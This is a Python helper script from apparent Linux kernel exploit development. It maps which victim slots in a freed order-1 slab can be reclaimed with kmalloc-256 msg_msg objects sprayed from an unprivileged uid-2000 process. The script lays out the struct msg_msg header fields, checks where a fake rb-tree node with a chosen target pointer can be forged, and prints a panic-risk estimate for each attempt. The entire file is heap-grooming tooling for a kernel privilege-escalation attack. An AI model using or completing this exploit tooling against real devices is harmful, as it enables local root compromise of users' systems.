#!/usr/bin/env python3
"""Safety map for reclaiming the freed order-1 slab with kmalloc-256 objects.

Device fact (/proc/slabinfo): kmalloc-256 has pagesperslab=2 and objperslab=32,
i.e. an order-1 slab of 32 * 256 = 8192 bytes.  That is the one general-purpose
order-1 cache whose content a uid-2000 process can both fill and keep alive
(msgsnd -> struct msg_msg, user data at +0x30).

struct msg_msg (5.10):
    0x00 .. 0x0f  m_list (kernel list pointers, NOT controllable)
    0x10 .. 0x17  m_type (fully controllable via msgsnd, may be 0)
    0x18 .. 0x1f  m_ts   (message length, we choose 81..208 for this size class)
    0x20 .. 0x27  next   (NULL for a one-segment message)
    0x28 .. 0x2f  security (SELinux blob pointer, NOT controllable)
    0x30 .. 0xff  user data (fully controllable)

For every possible victim slot n we need three qwords at slab offsets
    o   = 0x78 + 0x118*n      -> must be 0
    o+8                       -> must be 0
    o+0x10                    -> must be the target pointer
and each of them must either sit fully in user data, or coincide with a header
field whose value we can force to the required one.
"""
NODE_OFF = 0x78
STRIDE = 0x118
OBJS = 29
OBJ = 256
DATA = 0x30

# header byte ranges we can force to 0 safely
ZEROABLE = [range(0x10, 0x20), range(0x20, 0x28)]   # m_type(+m_ts partially), next
# m_ts is our message length -> cannot be 0 while still landing in this cache


def region(off):
    r = off % OBJ
    if r >= DATA:
        return 'data'
    if r >= 0x20:
        return 'next'          # NULL -> 0
    if r >= 0x10:
        return 'mtype'         # controllable, but only the full qword at 0x10
    return 'list'              # m_list, not controllable


def field_ok(off, want_zero):
    """can this qword be made 'all zero' (want_zero) or '= T' (not want_zero)?"""
    r = off % OBJ
    if r + 8 <= OBJ and r >= DATA:
        return True, 'data'
    if r + 8 <= OBJ and 0x20 <= r < 0x28:
        return (want_zero, 'next=NULL')
    if r == 0x10:                       # m_type exactly
        return (True if want_zero else False), 'm_type'
    if 0x18 <= r <= 0x1f or 0x28 <= r <= 0x2f or r < 0x10:
        return False, region(off)
    if r + 8 > OBJ:                     # straddles into the next object's header
        return False, 'straddle'
    return False, region(off)


def main():
    safe = []
    for n in range(OBJS):
        o = NODE_OFF + n * STRIDE
        ok_pc, w1 = field_ok(o, True)
        ok_rr, w2 = field_ok(o + 8, True)
        ok_rl, w3 = field_ok(o + 0x10, False)
        ok = ok_pc and ok_rr and ok_rl
        if ok:
            safe.append(n)
        print('slot %-2d o=%#06x pc:%-10s rb_right:%-10s rb_left:%-10s %s'
              % (n, o, w1, w2, w3, 'SAFE' if ok else 'unsafe'))
    print('\nsafe slots: %d/%d -> %s' % (len(safe), OBJS, safe))
    print('unsafe: %d/%d  => panic risk per attempt ~%.0f%%'
          % (OBJS - len(safe), OBJS,
             100.0 * (OBJS - len(safe)) / OBJS))


if __name__ == '__main__':
    main()
